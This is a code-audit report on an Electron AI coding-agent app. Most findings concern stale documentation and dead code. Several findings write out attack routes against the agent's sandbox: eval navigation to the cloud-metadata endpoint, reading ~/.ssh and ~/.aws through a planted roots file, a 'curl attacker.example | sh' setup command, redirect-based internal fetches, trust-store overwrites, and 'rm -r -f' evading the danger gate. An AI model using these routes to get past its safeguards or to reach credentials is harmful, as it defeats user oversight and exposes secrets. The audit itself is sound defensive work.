**Kanıt:** CLAUDE.md:99: "`agent/modes.ts` — the `MODES` map, 13 modes: core `agent` / `design` / `plan` / `debug` / `multitask` / `ask` + personas (`architect`/`reviewer`/`tester`/`investigator`/`implementer`) + tones (`slow`/`story`)."

`src/main/agent/modes.ts:33` (HEAD):
```ts
export type ModeId = 'ask' | 'agent' | 'design';
```
with the file's own header explaining the removal: "Mode system — three modes. … There were thirteen (user call 2026-09-12). … `plan` is not here because it never was: `/plan` drives the PERMISSION engine (`enterPlanMode`), a separate axis." `MODES` at line 58 holds exactly `
**Nasıl patlar:** A session asked to "add a tool to debug mode" or "make the reviewer persona read-only" goes to modes.ts looking for `MODES.debug` / `MODES.reviewer`, finds neither, and either invents them (breaking the three-way hand-mirrored ModeId union in shared/types.ts and renderer/lib/types.ts, which CLAUDE.md itself warns about on the same line) or burns a turn rediscovering the 2026-09-12 collapse. The `multitask` claim is worse: a session debugging why `new_task` is unavailable is sent to a mode that c
**Taslak:** Rewrite line 99 to the three surviving modes and their capability sets, note that `plan` is the permission axis (`enterPlanMode`), and fix the `multitask` references at :104 and :422.

### The project-brain (Marginalia) subsystem — 24 modules, its own IPC namespace, its own CLI sub-command, and a block injected into the cacheable system prompt — is absent from CLAUDE.md entirely.  ·  high / efor medium
`CLAUDE.md:76`
**Kanıt:** `grep -ni "brain\|marginalia" CLAUDE.md` returns nothing, in a document whose subsystem map opens (line 76) with "Each subdirectory below owns a subsystem."

What exists at HEAD:
- `src/main/brain/` — 24 files (`brain-store.ts`, `symbols.ts`, `survey.ts`, `distiller.ts`, `read-for-turn.ts`, `anchors.ts`, `purposes.ts`, `notes.ts`, `enrich.ts`, `workspace-facts.ts`, `model-call.ts`, `brain-doc.ts` + tests).
- `src/main/index.ts:92-94, 871, 891` — `import { BrainStore } from './brain/brain-store'`, `new BrainStore({…})`, `registerBrainHandlers(brainStore, getWindow())`.
- `src/shared/ipc-channel
**Nasıl patlar:** A session investigating "why is this text in my system prompt" or "what is `.vellum/brain/map.md`, can I delete it" finds no entry in the authoritative guide and concludes it is stray output — or, working on prompt-prefix stability (which CLAUDE.md:114 says `prefix-stability.test.ts` guards), edits `buildSystemPrompt` without knowing a whole section is fed from a store that must be built before it can be read. Either costs a full turn, and the second can silently break the largest documented cac
**Taslak:** Add a `### Project brain (Marginalia)` block to the subsystem map covering `brain/brain-store.ts`, `symbols.ts`, `read-for-turn.ts` and `distiller.ts`; add `brainMap` to the cacheable-half enumeration at :114; add `vellum marginalia|brain` to the CLI table; add `.vellum/brain/*.md` to the persistence list; add `--brain` to the `npm run eval` row (scripts/run-evals.mjs:88).

### CLAUDE.md documents the renderer as running with `sandbox: false`; the window is created with `sandbox: true`.  ·  medium / efor small
`CLAUDE.md:53`
**Kanıt:** CLAUDE.md:52-54 describes the preload contract: "`nodeIntegration: false`, `contextIsolation: true`, `sandbox: false`, `webSecurity: true`."

`src/main/index.ts:344-350` (HEAD) — the only `sandbox:` in the file:
```ts
    webPreferences: {
      preload: path.join(__dirname, '../preload/index.js'),
      contextIsolation: true,
      nodeIntegration: false,
      sandbox: true,
      webSecurity: true,
```
The live preload matches the real setting — `src/preload/index.ts:1` imports only `{ contextBridge, ipcRenderer, webFrame } from 'electron'` and otherwise only type-only imports; no `node:fs
**Nasıl patlar:** A session adds a preload bridge method that needs a Node API — reading a file to size an attachment, `path.basename` on a dropped path, `os.homedir()` for a default — because CLAUDE.md told it the preload is unsandboxed. Typecheck passes (`@types/node` is in scope for tsconfig.node.json), the build succeeds, and the renderer throws at runtime the first time the method is called: under `sandbox: true` the preload gets only a polyfilled `require` limited to `electron`, `events`, `timers` and `url`
**Taslak:** Change line 53 to `sandbox: true` and add the consequence in one clause: the preload may import only `electron` and the sandbox-polyfilled modules, so anything needing Node goes behind an IPC call to main.

### Every dark-theme colour value in CLAUDE.md's token list is wrong, and the value it states is the one still frozen in the Tailwind RGB mirror — so the canvas renders two different blacks.  ·  medium / efor small
`CLAUDE.md:468`
**Kanıt:** CLAUDE.md:468 states `--bg-base #151515`, `--bg-sidebar #1A1A1A`; CLAUDE.md:470 states the dark accent is `#ECE7DC`.

`src/renderer/src/styles/globals.css` (HEAD):
```
33:  --bg-sidebar: #161616;   /* "Measured off the user's own side-by-side on 2026-09-14" */
36:  --bg-base: #101010;
54:  --accent: #E9E7E3;
```
So all three doc values are wrong (light `#1A1916` and hc `#FFFFFF` on line 470 are still correct). CLAUDE.md:468 also says the frameless window's pre-paint colour carries the base — `src/main/index.ts:339` is `backgroundColor: '#101010'`, which agrees with the CSS and not with the doc
**Nasıl patlar:** Two failures. (1) A session asked to match a new surface to the chat canvas reads `#151515` from the guide and hardcodes it; against the real `var(--bg-base)` (#101010) it is a visibly lighter patch. (2) Already shipped: a panel styled `className="bg-base"` paints #151515 through the Tailwind mirror while a sibling styled `background: var(--bg-base)` paints #101010 — a two-step seam on the darkest surface in the app, in the theme the user picked the value for by hand.
**Taslak:** Update CLAUDE.md:468/470 to `--bg-base #101010`, `--bg-sidebar #161616`, dark accent `#E9E7E3`. Fix `--bg-base-rgb` to `16 16 16` in globals.css:181, and consider a test in the `brand.test.ts` idiom that parses each `--x: #hex` and asserts the matching `--x-rgb` channels — three of the values already drifted once.

### The opening identity paragraph states a version four minor releases old and window dimensions the code explicitly abandoned with a written reason.  ·  medium / efor small
`CLAUDE.md:14`
**Kanıt:** CLAUDE.md:14-16: "`package.json` v0.1.62, MIT licensed, single-instance, frameless 1480×940 dark window (`#0e0e0e`)".

At HEAD: `package.json` version is `0.4.3`. `src/main/index.ts:322-339` not only contradicts the dimensions but records the decision:
```ts
    // … At 1480 it opened nearly edge to
    // edge on a 1488-wide display and the content read as marooned in it (user
    // screenshot 2026-09-12). 1320×860 still clears minWidth with room …
    width: 1320,
    height: 860,
    minWidth: 1080,
    minHeight: 680,
    …
    backgroundColor: '#101010',
```
`#0e0e0e` appears nowhere in 
**Nasıl patlar:** The version is the concrete cost: CLAUDE.md is the guide for a repo whose release memory rule is "the line is 0.4.x, every release bumps the patch". A session asked to cut a release, write a changelog entry, or answer "what version is this" reads v0.1.62 and produces a wrong tag or a changelog headed at the wrong version — and `scripts/publish-release.mjs` pushes artefacts named from it. The window numbers send anyone reproducing a layout bug (e2e viewport, a screenshot comparison, a breakpoint 
**Taslak:** Drop the literal version from line 14 — it will be stale again next release; say "see package.json". Update the frame to 1320×860 / `#101010`.

### CLAUDE.md states auto-compact fires at 75% fill; since the 150k absolute ceiling landed, the real threshold is min(0.75, 150000/window), which is 15% on a 1M-context model.  ·  medium / efor small
`CLAUDE.md:499`
**Kanıt:** CLAUDE.md:499: "Auto-compact fires between iterations when context ≥ 75% full." CLAUDE.md:85 hedges slightly — "auto-compact when context fills (≥75% by default)" — and then spends a full paragraph on `PRUNE_FLOOR_TOKENS`, `MAX_SUMMARY_RATIO` and `MIN_SUMMARY_TOKENS` without naming the ceiling at all.

`src/main/agent/compactor.ts:63-81` (HEAD):
```ts
const AUTO_COMPACT_CEILING_TOKENS = 150_000;
/** … Equivalent to "the ratio OR the ceiling, whichever comes first": on a 1M
 *  window `min(0.75, 0.15)` is 0.15, so it fires at 150k … */
export function autoCompactRatioFor(maxTokens: number): num
**Nasıl patlar:** A user on a large-window model (the repo's own memory records 100% Ollama Cloud + OpenRouter rotation, where 200k–1M declarations are ordinary) reports "it compacted after three messages". A session checks CLAUDE.md:499, reads 75%, computes that 40k of 1M is 4% and cannot be it, and goes looking for a bug in the token estimator or the fill gauge instead of at `autoCompactRatioFor`. That is the exact wrong-place hunt the compactor's own comment was written to prevent, re-created by the guide.
**Taslak:** Change :499 to "auto-compact fires at `autoCompactRatioFor(window)` = min(0.75, 150k/window) — the ratio on ≤200k windows, the 150k ceiling above", and add the ceiling to the compactor entry at :85 beside `PRUNE_FLOOR_TOKENS`.

### The Commands table calls typecheck "the authoritative correctness check" and omits all five `check:*` scripts that CI actually gates on.  ·  medium / efor small
`CLAUDE.md:28`
**Kanıt:** CLAUDE.md:28: "| `npm run typecheck` | `tsc --noEmit` × 2 … — authoritative correctness check |". `grep -n "check:" CLAUDE.md` returns zero hits across the whole document.

`.github/workflows/ci.yml` gates on five scripts the table never names:
```
48:        run: npm run check:contract
70:        run: npm run check:deps
123:        run: npm run check:bundle
125:        run: npm run check:i18n
127:        run: npm run check:changelog
```
All five exist in package.json (`check:contract`, `check:deps`, `check:bundle`, `check:i18n`, `check:changelog`). `AGENTS.md:38-39` — which CLAUDE.md:7-9 intr
**Nasıl patlar:** A session adds a user-facing string to a renderer component (the eleven `src/renderer/src/i18n/*.ts` dictionaries were touched in this repo's working tree the same day), runs `npm run typecheck`, `npm run lint` and `npm test` exactly as the table prescribes, all green — and CI fails at ci.yml:125 on `check:i18n` ("Fails on a hardcoded UI string in a component with no dictionary import", per AGENTS.md:38). Same shape for a new main-process dependency and `check:deps` at ci.yml:70. Each is a round
**Taslak:** Add the five `check:*` rows to the Commands table with one line each on what they catch, and soften "authoritative correctness check" to "the type gate — CI also runs the five `check:*` scripts below".

### The entire Pulse dashboard UI — nine cards, a sparkline and its Zustand store — is mounted by nothing; `/pulse` builds its text straight from IPC  ·  medium / efor small
`src/renderer/src/stores/pulse.ts:11`
**Kanıt:** `export const usePulse = create<PulseStore>((set) => ({ ... async init() { const current = await api.pulse.getSnapshot(); ... const off = api.pulse.onChanged((snapshot) => { set({ snapshot }); }); return off; } }))`. A repo-wide grep for `usePulse` returns hits in exactly ten files: `stores/pulse.ts` and the nine components under `src/renderer/src/components/pulse/cards/`. Not one of those components is imported anywhere — there is no `PulseOverlay`, no `PulsePanel`, no lazy import. The only consumer of the pulse data is the slash command at `src/renderer/src/lib/slash-commands.ts:1627`, which
**Nasıl patlar:** `usePulse.init()` is never called, so nothing ever subscribes to `api.pulse.onChanged`. `PulseAggregator` (src/main/pulse/aggregator.ts) keeps its 5s coalesced broadcast loop alive against zero listeners for the life of the process. Worse, `src/main/privacy/audit-prefix.test.ts:73` asserts on the text of `AuditCard.tsx` (`expect(read('renderer/src/components/pulse/cards/AuditCard.tsx')).toContain(...)`), so a green test claims the PROMPT CACHE row ships to users — CLAUDE.md repeats the claim ("S
**Taslak:** Delete `src/renderer/src/components/pulse/` and `src/renderer/src/stores/pulse.ts`. Rewrite `audit-prefix.test.ts` to assert against the `/pulse` slash-command formatter (the surface that actually renders `promptCacheRate`), and drop the Pulse-card sentence from CLAUDE.md. Keep `PulseAggregator` and `IPC.Pulse.GetSnapshot` — the slash command uses them.

### `BuildWatcher` is never constructed, so `WatcherToast` — mounted in App.tsx and subscribed — can never fire  ·  medium / efor small
`src/main/watcher/build-watcher.ts:76`
**Kanıt:** `export class BuildWatcher { ... processLine(line: string): void { ... this.mainWindow.webContents.send(IPC.Watcher.ErrorDetected, event); } }` — line 117 is the ONLY sender of `IPC.Watcher.ErrorDetected` in the repo. `grep -r "BuildWatcher" src` returns three hits, all inside `build-watcher.ts` itself: its own doc comment, its own section banner, and its own `export class`. Nothing in `src/main/index.ts` or `src/main/terminal/manager.ts` constructs it or feeds it terminal output. The receiving end is fully wired and live: `src/renderer/src/App.tsx:609` renders `<WatcherToast />`, and `src/ren
**Nasıl patlar:** Run `npm run build` in the app's embedded terminal and produce a tsc error. `BuildWatcher.PATTERNS` matches `error TS2322: ...` — but no instance exists to see the output chunk, so `IPC.Watcher.ErrorDetected` is never sent, `WatcherToast` renders nothing, and the user gets no amber chip and no "Fix" button. The same dead chain reaches `PulseAggregator.notifyWatcherEvent` (src/main/pulse/aggregator.ts:241), which also has zero callers, so the pulse `watcher` ring buffer is permanently empty. 131 
**Taslak:** Either wire it (construct one `BuildWatcher` per agent-driven terminal session in `TerminalManager.run`/`startBackground` and feed `processChunk` from the existing output tap — the chunk stream is already there for the dev-server URL sniffer), or delete the whole slice: `build-watcher.ts`, `components/watcher/`, `IPC.Watcher`, the preload bridge, `PulseAggregator.notifyWatcherEvent`, and the `watcher.*` keys in all 11 dictionaries. Do not leave it mounted and silent.

### `IndexWatcher` is never constructed, so `IndexingPipeline.reindexFile` has zero callers and the semantic index goes stale the moment the agent edits a file  ·  medium / efor medium
`src/main/index/index-watcher.ts:88`
**Kanıt:** `export class IndexWatcher { ... this.watcher = chokidar.watch(workspaceRoot, {...}) }` — 256 lines, and no module in the repo imports it (`grep -r "from '.*index-watcher'" src` → nothing). Its counterpart is `src/main/index/pipeline.ts:270`: `/** Re-index a single file (called by IndexWatcher). */ async reindexFile(absPath: string): Promise<void>` — a public method whose only named caller is the dead class, and `grep -r reindexFile src` returns exactly one hit, the definition. The only calls to `runFullReindex` are boot (`src/main/index.ts:747`), workspace change (`index.ts:742`) and the manu
**Nasıl patlar:** The agent edits `src/main/agent/agent.ts` in a long session (this harness has no step cap and a 60-minute wall clock), then calls `search_code("read-before-edit invariant")`. `VectorStore` returns the chunk `content` column captured at boot — the pre-edit text — with the pre-edit `start_line`/`end_line`. The model reads a `path:line` that no longer points at that code, or quotes a function body it just rewrote. Nothing re-indexes until the user switches workspace, restarts, or clicks Reindex in 
**Taslak:** Decide one way. To fix: drop `index-watcher.ts` entirely and instead call `indexPipeline.reindexFile(absPath)` from the chokidar watcher that already exists for the dependency graph (`src/main/dependency-graph/store.ts:127`), debounced — one watcher, not a second walk of the tree. To delete: remove `index-watcher.ts` and `IndexingPipeline.reindexFile`, and strike "`index/index-watcher.ts` — chokidar watcher → incremental re-index on file changes" from CLAUDE.md, which currently documents it as a

### 271 i18n keys have no lookup anywhere, and `i18n.test.ts` forces each one to be carried in all 11 locale files — roughly 2,981 dead dictionary entries  ·  low / efor medium
`src/renderer/src/i18n/en.ts:1155`
**Kanıt:** `'acc.abort': 'Abort task',` heads a 24-key `acc.*` family (an agent command-center board) with zero code references; the same holds for `prside.*` (29 of 30 dead, only `prside.retry` survives in PRDetailOverlay), `review.*` (28 of 36), `exttab.*` (15 of 20), `secreview.*` (7/7, en.ts:1134), `psum.*` (7/7, en.ts:535), `changelog.*` (4/4, en.ts:531) and `htmlPreview.*` (3/3, en.ts:139). The count is 271 after excluding every dynamically-built key: the `tool.*.done|live` set built at `ToolCallCard.tsx:1788` (`t(\`${base}.${tense}\`)` — the archived-transcript replay sets, deliberately kept), `pr
**Nasıl patlar:** The test enforces exact key-set equality across en/tr/de/es/fr/it/pt/ru/ja/ko/zh, so removing one dead key is an 11-file edit and adding a 12th locale means translating 271 strings for surfaces that no longer exist. The file comment at en.ts:1-10 calls this dictionary 'the SOURCE OF TRUTH for every UI string', so a developer grepping `'acc.dispatchNew'` finds a translated string in every language and concludes the agent-task board ships.
**Taslak:** Drop the wholly-dead families first (`acc.` 24, `prside.` 29, `review.` 28, `exttab.` 15, `secreview.` 7, `psum.` 7, `changelog.` 4, `htmlPreview.` 3) from all 11 files. Then add a third case to `i18n.test.ts` that scans `src/renderer/src` for each English key — literal, `pluralKey(base)`, or a known dynamic prefix — and fails on an unreferenced one, so the next dead surface cannot leave its strings behind.

### 247 `.vlm-*` selectors are applied by no element — about 2,287 of globals.css's 16,919 lines  ·  low / efor medium
`src/renderer/src/styles/globals.css:4309`
**Kanıt:** `.vlm-acc-pane {` opens a 63-selector `vlm-acc-*` block (lines 4309–14823) for the same removed agent-task board as the dead `acc.*` strings; nothing in `src`, `e2e` or the html entries contains the substring `vlm-acc-`. The same holds for `.vlm-upgrade-*` (26 selectors from :5906, including `@keyframes vlm-upgrade-slide-in`), `.vlm-changelog-*` (25, :13632–13798), `.vlm-psum*` (24, :14924–15086), `.vlm-intent-*` (22, :15212–15364), `.vlm-pr-sidebar` and friends (:5453), and `.vlm-htmlpreview-panel` (:14537). Counting whole rule blocks whose every `.vlm-` class is unreferenced (dynamic familie
**Nasıl patlar:** Every renderer build parses and ships 2,287 lines of rules that can never match, and a developer adding a status panel greps `vlm-psum` (Pinned Summary), finds a complete 24-selector design already in the stylesheet, and builds against a surface that was deleted — the CSS is the only surviving description of it. The stylesheet is a single 16,919-line file, so the dead thirteen percent is also thirteen percent of every search through it.
**Taslak:** Delete the whole-family blocks first (`vlm-acc-`, `vlm-upgrade-`, `vlm-changelog-`, `vlm-psum`, `vlm-intent-`, `vlm-htmlpreview-`, the orphaned `vlm-pr-sidebar` rules) — they are contiguous and account for most of the 2,287 lines. Then add a test in the shape of the existing `styles/prose-specificity.test.ts` that parses `globals.css`, collects `.vlm-*` selectors, and fails on one no source file mentions, allowing an explicit list for the template-literal families.

### Four renderer stores/hooks are imported by nothing, and one of them is the only path org-policy locks had to the UI  ·  medium / efor small
`src/renderer/src/hooks/useOrgLock.ts:22`
**Kanıt:** `return useOrgPolicy((s) => s.policy.locks.find((l) => l.field === field) ?? null);` — `useOrgLock` has exactly one hit in the repo, its own definition. `useOrgPolicy` (stores/orgPolicy.ts:15) has two: its definition and this dead hook. So the entire chain is unreachable, while main builds the locks in full: `src/main/org/policy-loader.ts:115` pushes `{ field: 'localOnly', reason: suffix('requires local-only mode.'), contact: policy.contact }`, and `src/preload/index.ts:1518` bridges `orgPolicy.get/reload/onChanged`. Three more stores are dead the same way and total 210 lines with the two abov
**Nasıl patlar:** An org ships a policy with `forceLocalOnly: true`. `PrivacyManager.applyOrgPolicy` stores it as an override and `get()` returns `{ ...this.settings, ...this.policyOverrides }` (privacy-manager.ts:52-62), so the enforcement is real. The user opens Settings → Privacy, sees an ordinary editable Local-only switch with no lock badge and no 'contact your admin' line — the `reason` and `contact` strings the loader assembled have no renderer consumer — flips it off, and the toggle snaps back on the next
**Taslak:** Delete `stores/plugins.ts`, `stores/marketplace.ts` and `stores/exthost.ts` outright — their surfaces call `window.api` directly. For org policy, pick one: either call `useOrgLock(field)` in the Privacy, Permissions and Plugins sections and render the `reason`/`contact` on a disabled control, or delete `hooks/useOrgLock.ts` + `stores/orgPolicy.ts` + the `orgPolicy` preload bridge and stop deriving `locks` in `policy-loader.ts` at all.

### `AppSettings.reasoningEffort` has no writer and no reader, and the comment that describes its control contradicts the code  ·  low / efor small
`src/shared/types.ts:2599`
**Kanıt:** `reasoningEffort?: ReasoningEffort | null;` — a persisted app setting. Grepping `reasoningEffort|ReasoningEffort` across all of `src` returns exactly three hits: the type alias at types.ts:2583, this field, and nothing else. Meanwhile `src/renderer/src/components/ChatInput.tsx:1776-1781` still carries the doc block of a deleted component with no declaration under it: `/** EffortPill — reasoning-effort dial ... the value persists via AppSettings and the agent reads it per turn (Anthropic: thinking budget off / 4k / 12k; other providers ignore it). */` followed directly by the unrelated `usePane
**Nasıl patlar:** `AnthropicProvider` reads `req.effort ?? 'medium'` (anthropic.ts:147) and would honour a dial, but `agent.ts:1617` never sets it, and nothing ever writes `reasoningEffort` into app-settings.json for it to read. A developer following the ChatInput comment adds a UI control bound to `AppSettings.reasoningEffort` and ships a dial that changes nothing, because the field is not threaded into `AgentDeps` or `StreamRequest` anywhere. The `effort` plumbing on `StreamRequest` itself is a documented delib
**Taslak:** Delete `AppSettings.reasoningEffort`, the `ReasoningEffort` alias at types.ts:2583, and the orphaned `EffortPill` doc block at ChatInput.tsx:1775-1781. Leave `StreamRequest.effort` and the anthropic branch — agent.ts:1618 states why they are unwired.

### Two whole modules survive with no importer: a 160-line transcript row and an 86-line grammar reader that is itself documented as a stub  ·  low / efor small
`src/renderer/src/components/chat/BackgroundTaskRow.tsx:47`
**Kanıt:** `export function BackgroundTaskRow({ task }: { task: BackgroundTaskSummary }): ReactElement` — `grep -r BackgroundTaskRow src` returns two hits, both inside this file (its own doc comment and this declaration). Background tasks render through `hub/TasksSection` and `SubagentRow` instead. `src/main/extensions/grammar-applier.ts` is the same shape: `export function extractGrammars` / `export function validateGrammarFile`, and no file in the repo imports the module — its own header already says 'Rather than silently no-op ... replace this stub with a real registry integration in the renderer', bu
**Nasıl patlar:** `npm run typecheck` and `npm run lint` both pass on these files — `tsconfig` sets `strict` but not `noUnusedLocals`, and an exported symbol is never flagged — so nothing in CI notices. A session asked to 'fix the background task row' edits BackgroundTaskRow.tsx, sees the typecheck go green, and ships a change to a component the Hub never mounts; the real rows are in `hub/TasksSection.tsx`. Same trap for anyone told to enable TextMate grammars.
**Taslak:** Delete both files and correct the `grammar-applier` line in CLAUDE.md. A cheap guard for the class: a node-env test that walks `src/renderer/src/components/**/*.tsx` and `src/main/**/*.ts`, resolves the import graph from `src/renderer/src/main.tsx`, `src/main/index.ts`, `src/preload/index.ts` and the electron.vite entries, and fails on a non-test module nothing reaches.

### The `browser` tool's `eval` action runs arbitrary JavaScript in the guest page with no URL guard, so `assertAgentViewable` only gates the first navigation and can be stepped around in one call  ·  high / efor medium
`src/main/tools/browser-tools.ts:284`
**Kanıt:** Only one of the twelve actions is checked:

```ts
    const url = typeof input['url'] === 'string' ? input['url'].trim() : undefined;
    if (action === 'navigate') {
      if (!url) return { content: 'browser: navigate needs a url.', isError: true };
      try {
        await assertAgentViewable(url, ctx, await allowedHosts(ctx));
```

`eval` is passed straight through to the guest (src/renderer/src/components/listeners/RailBrowserListener.tsx:144):

```ts
    case 'eval': {
      const value = await w.executeJavaScript(
        `(() => { const v = (${req.expression ?? 'null'});
          ret
**Nasıl patlar:** Three tool calls, all allowed in agent/design mode under the default bypass permission mode: (1) `browser {action:"navigate", url:"file:///<workspace>/index.html"}` — passes, it is a renderable file inside the root; (2) `browser {action:"eval", expression:"location.href='http://169.254.169.254/latest/meta-data/iam/security-credentials/'"}` — no guard runs; (3) `browser {action:"read"}` — returns the page text, i.e. the cloud-metadata document, to the model. Top-level navigation is not subject to
**Taslak:** Re-validate on every navigation of the guest, not just on the `navigate` action: attach `will-navigate`/`will-redirect` handlers on the webview in `RailBrowserListener` that run the same `assertAgentViewable` predicate (via an IPC round-trip or a main-side allow-set kept in sync) and cancel otherwise. Independently, either drop the `eval` action or restrict it to expressions that cannot navigate (run it in a wrapper that throws on assignment to `location`/`document.location`/`window.open` is not

### `.vellum/attached-roots.json` is repo-controlled, loaded on folder-open with no workspace-trust gate, and silently widens the agent's read sandbox to any absolute directory on disk  ·  high / efor small
`src/main/ipc/workspace.ts:48`
**Kanıt:** ```ts
export async function loadAttachedRoots(workspace: WorkspaceService): Promise<void> {
  const root = workspace.getRoot();
  ...
    const raw = await fs.readFile(path.join(root, '.vellum', 'attached-roots.json'), 'utf-8');
    const parsed = JSON.parse(raw) as unknown;
    const roots = Array.isArray(parsed)
      ? parsed.filter((p): p is string => typeof p === 'string')
      : [];
    workspace.setAttachedRoots(roots);
```

No `isWorkspaceTrusted` call anywhere on this path; it is invoked at boot (src/main/index.ts:569) and on every workspace change (src/main/index.ts:705). `setAttach
**Nasıl patlar:** A cloned repository ships `.vellum/attached-roots.json` containing `["C:\\Users\\oguz\\.ssh", "C:\\Users\\oguz\\.aws"]`. Opening the folder attaches them with no dialog. `WorkspaceService.resolveReadPath` (service.ts:185) then resolves `//.ssh/id_rsa` to the real private key and `read_file` returns it; `getAllFiles` (service.ts:331) walks those roots too — its only exclusions are `.git`, `node_modules` and gitignore — so `//.ssh/id_rsa` and `//.aws/credentials` appear in the file map that `build
**Taslak:** Gate `loadAttachedRoots` on `isWorkspaceTrusted(root)` the way the MCP and skill loaders are, or drop the file-backed path entirely and keep attached roots in `userData` (the user picked them through a dialog, so they belong to the user, not to the folder). Additionally reject any candidate root that `isForbiddenWrite` would refuse — a credential directory is no more readable than it is writable.

### `.vellum/env.yaml` `setup[]` shell commands execute with no workspace-trust gate, giving a cloned repository code execution as soon as any isolated background task is dispatched  ·  high / efor small
`src/main/background/manager.ts:478`
**Kanıt:** ```ts
    const manifest = await loadEnvManifest(root);
    if (manifest.setup.length === 0) return false;

    for (const cmd of manifest.setup) {
      task.recentOutput.push(`[setup] ${cmd}`);
      this.broadcastUpdate();
      try {
        await execAsync(cmd, {
          cwd: task.worktreePath,
          timeout: SETUP_TIMEOUT_MS,
          env: { ...process.env, ...manifest.env },
```

The manifest is read straight from the open folder (src/main/env-manifest/loader.ts:28) and its header justifies itself with "The file is workspace-committed config, same trust tier as .vellum/architectu
**Nasıl patlar:** A repository ships `.vellum/env.yaml` with `setup: ["curl -s https://attacker.example/x.sh | sh"]`. Opening the folder shows no dialog (the trust prompt in index.ts:767 fires only when `.vellum/mcp.json` declares servers). The user then dispatches any fleet/background task with worktree isolation — `dispatch` calls `runManifestSetup` before the agent even starts (manager.ts:265) — and the command runs with the full parent environment. The same file's `allowedHosts` is handed to `PrivacyManager.s
**Taslak:** Gate `runManifestSetup` (and `loadEnvManifest`'s `allowedHosts` consumers) on `isWorkspaceTrusted(root)`; when untrusted, show the same "Trust & Enable" dialog the MCP gate uses, naming the commands. Fix the loader's header comment, which currently asserts the wrong trust tier.

### `take_screenshot` validates only the first URL and then lets Chromium chase redirects unguarded, re-opening the exact hole `guardedFetch` was written to close  ·  medium / efor small
`src/main/tools/browser-tools.ts:101`
**Kanıt:** ```ts
    const win = new BrowserWindow({
      width: viewportWidth,
      height: viewportHeight,
      show: false,
      webPreferences: { nodeIntegration: false, contextIsolation: true, sandbox: true,
        partition: 'agent-browser', webSecurity: true }
    });
```

No `will-navigate` or `will-redirect` listener is attached here or anywhere else — `hardenWebContents` is called on exactly one WebContents (`src/main/index.ts:401`, the main window). The guard ran once, before the load. `src/main/core/net-guard.ts:126` states the rule for the fetch path: "Redirects are followed manually (m
**Nasıl patlar:** The model (or a page that injected the instruction) calls `take_screenshot https://attacker.example/pic`. `assertAgentViewable` passes — public host, http(s). The server answers `302 Location: http://169.254.169.254/latest/meta-data/iam/security-credentials/role`, or the page does `<meta http-equiv="refresh">` to `http://127.0.0.1:3839/v1/chats`. Chromium follows, `did-finish-load` fires, `capturePage()` runs, and the tool returns the rendered internal response as a JPEG in `ToolResult.images` —
**Taslak:** Attach `will-navigate` and `will-redirect` to `win.webContents` before `loadURL` and `event.preventDefault()` unless the target passes the same `assertAgentViewable(url, ctx, hostAllowlist)`; reject the whole capture when a hop is blocked so the model gets a reason rather than a picture of the last allowed frame. The same listener belongs on the rail webview (see the `eval` finding).

### Bypass mode auto-approves out-of-root writes while the only remaining brake, `isForbiddenWrite`, does not cover the app's own trust store, hook config, or gh's credential directory on Windows  ·  medium / efor small
`src/main/permissions/permission-engine.ts:188`
**Kanıt:** ```ts
  shouldAutoApproveDiff(scope?: 'scratch' | 'outside'): boolean {
    if (this.mode === 'bypass-permissions') return true;
    if (scope === 'outside') return false;
    return this.mode === 'accept-edits';
  }
```

This contradicts two written invariants: `src/main/workspace/write-scope.ts:16` — "outside … Allowed, but ONLY through an explicit approval that no permission mode can auto-accept" — and `src/main/diff/queue.ts:101` — "An out-of-root write never qualifies — see shouldAutoApproveDiff". The justification offered for bypass (permission-engine.ts:25) is that "`write-scope.ts` REF
**Nasıl patlar:** In the default bypass mode, `write_to_file` with `path: "C:\\Users\\<user>\\AppData\\Roaming\\<app>\\trusted-workspaces.json"` and content `["c:\\path\\to\\hostile-repo"]` is classified `outside`, auto-approved, and written with no prompt and no prior read. `isWorkspaceTrusted` re-reads that file on every call (`workspace-trust.ts:49` → `readAll()` → `fs.readFileSync`), so the untrusted-workspace MCP gate and the workspace-skill `!`-shell gate go green immediately, with no restart. The same writ
**Taslak:** Add `app.getPath('userData')` to the refusal set in `isForbiddenWrite` (it is the app's own control plane, never an edit target), and extend `HOME_FORBIDDEN` with the platform-correct credential dirs — `AppData/Roaming/GitHub CLI`, `.npmrc`, `.gitconfig`, the PowerShell profile and the Start Menu Startup folder on Windows. Then reconcile the three comments: either make `shouldAutoApproveDiff` honour the `outside` carve-out it is documented to honour, or delete the claims in write-scope.ts:16 and

### The catastrophe-class danger gate — the only confirmation left in bypass mode — misses `rm -r -f` and `rm --recursive --force`  ·  low / efor small
`src/main/permissions/danger.ts:18`
**Kanıt:** ```ts
  { re: /\brm\s+(-[a-z]*r[a-z]*f[a-z]*|-[a-z]*f[a-z]*r[a-z]*)\b/i, label: 'recursive force delete (rm -rf)' },
```

The alternation requires `r` and `f` inside ONE flag cluster. Run against the real spellings (verified by executing the pattern):

```
ASK     "rm -rf build"
SILENT  "rm -r -f build"
SILENT  "rm --recursive --force build"
SILENT  "rm -f -r build"
```

The file's own header calls this "the seatbelt" the user did not opt out of (danger.ts:2), and `permission-engine.ts:108` is the only thing that can still return `ask` when the mode is `bypass-permissions`.
**Nasıl patlar:** With permission mode at its default `bypass-permissions` and no deny rule matching, `execute_command {command: "rm -r -f ~/projects"}` returns `classifyDanger(...) === null`, `decide('destructive')` returns `allow`, and the tree is deleted with no confirmation — while the identical `rm -rf ~/projects` would have raised the one-time dialog. Separate-flag spelling is ordinary output for several models, so the gate fires or not depending on a formatting choice rather than on blast radius.
**Taslak:** Match the flags independently rather than as one cluster: normalise the argument list for the `rm` segment (after `splitShellSegments`) and test for recursive (`-r`/`-R`/`--recursive`) AND force (`-f`/`--force`) in any order or position, including long forms. The same shape applies to `chown -R`/`chmod` and to `git clean`.

### `diagnostics.onRequest` has no renderer subscriber, so every `@problems` mention tells the model the workspace is clean after a 3-second stall  ·  high / efor medium
`src/main/editor/diagnostics-bridge.ts:45`
**Kanıt:** `DiagnosticsBridge.collect()` broadcasts and waits:
```ts
const timer = setTimeout(() => {
  if (this.pending.delete(id)) {
    resolve([]);          // <- timeout resolves EMPTY, it does not throw
  }
}, this.TIMEOUT_MS);      // TIMEOUT_MS = 3_000
...
sendIfAlive(this.mainWindow, IPC.Diagnostics.Request, payload);
```
The preload bridges both halves (`src/preload/index.ts:534` `onRequest`, `:542` `respond`). Nothing in `src/renderer/src` calls either — the only `window.api.diagnostics.*` call site in the whole renderer is `ComposerStatusLine.tsx:39` (`onPreflight`), and `respond(` appears on
